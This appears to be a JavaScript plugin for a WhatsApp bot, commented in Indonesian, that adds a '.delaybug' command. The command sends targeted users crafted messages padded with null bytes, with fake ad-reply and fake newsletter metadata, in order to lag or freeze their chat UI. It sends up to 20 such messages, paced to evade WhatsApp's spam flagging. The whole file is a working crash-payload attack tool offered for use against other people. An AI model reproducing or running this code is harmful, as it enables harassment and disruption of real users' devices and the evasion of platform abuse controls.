/**
 * DELAYBUG — Ngirim payload pesan yang bikin delay / freeze UI chat WA
 * Pake trik Null Byte (\u0000) + Fake Ad Reply + Fake Newsletter.
 * Command: .delaybug <jumlah> (reply/tag target kalo di grup)
 */

async function sendDelayPayload(sock, target) {
    if (!target) throw new Error("Target JID required")

    const payload = {
        extendedTextMessage: {
            text: "AMELIA KILL YOU" + "\u0000".repeat(1000) + "https://wa.me/stickerpack/D7eppeli",
            matchedText: "https://wa.me/stickerpack/D7eppeli",
            description: "\u74A7",
            title: "YuukeyD7eppeli",
            previewType: "NONE",
            jpegThumbnail: "",
            inviteLinkGroupTypeV2: "DEFAULT", 
            contextInfo: {
                externalAdReply: {
                    renderLargerThumbnail: true,
                    thumbnailUrl: "https://wa.me/stickerpack/D7eppeli",
                    sourceUrl: "https://wa.me/stickerpack/D7eppeli",
                    showAdAttribution: true,
                    body: "D | 7eppeli-Exposed",
                    title: "I\'ll Never Let U Go Again...\n-( 7-Ydz )"
                }, 
                isForwarded: true,
                forwardingScore: 999,
                forwardedNewsletterMessageInfo: {
                    newsletterName: "D | 7eppeli-Exploration",
                    newsletterJid: "13135550002@newsletter",
                    serverId: 1
                }
            }
        }
    }

    await sock.relayMessage(target, payload, { participant: { jid: target } })
}

const pluginConfig = {
    name: 'delaybug',
    alias: ['xheavensdeep', 'delay', 'freeze'],
    category: 'tools',
    description: 'Bikin delay / freeze UI chat WhatsApp target (Null byte payload)',
    usage: '.delaybug <jumlah>',
    example: '.delaybug 5',
    isOwner: true, // Wajib Owner biar gak disalahgunain
    isPremium: false,
    isGroup: true, 
    isPrivate: true,
    cooldown: 5,
    energi: 0,
    isEnabled: true
}

async function handler(m, { text, sock, prefix }) {
    // Tentukan target: default ke chat ini, atau ke orang yang di-reply/di-tag
    let target = m.chat
    if (m.isGroup) {
        if (m.quoted) target = m.quoted.sender
        else if (m.mentionedJid && m.mentionedJid[0]) target = m.mentionedJid[0]
    }

    // Parse jumlah dari text, default 1
    const args = (text || '').trim().split(/\s+/)
    const jumlah = parseInt(args[0], 10) || 1

    if (jumlah > 20) {
        return m.reply('❌ Maksimal 20 doang cuy! Lebih dari itu nomor bot lo bisa langsung dibanned WA.')
    }

    await m.react('⏳')

    let sukses = 0
    let gagal = 0

    for (let i = 0; i < jumlah; i++) {
        try {
            await sendDelayPayload(sock, target)
            sukses++
        } catch (e) {
            gagal++
            console.log(`[DELAYBUG] Gagal hit ke-${i + 1}: ${e.message}`)
        }
        // Jeda 1.5 detik biar gak kena spam-flag dari server WA
        await new Promise(r => setTimeout(r, 1500)) 
    }

    if (sukses > 0) {
        await m.react('✅')
        await m.reply(`✅ *DELAY BUG SUKSES!*\n\n- Target : ${target.split('@')[0]}\n- Sukses : ${sukses} kali\n- Gagal : ${gagal} kali\n\n_Coba cek chat target, dijamin nge-lag/ngelag!_`)
    } else {
        await m.react('❌')
        await m.reply(`❌ *Gagal semua!* Cek log, mungkin target gak valid atau koneksi lagi jelek.`)
    }
}

export { pluginConfig as config, handler }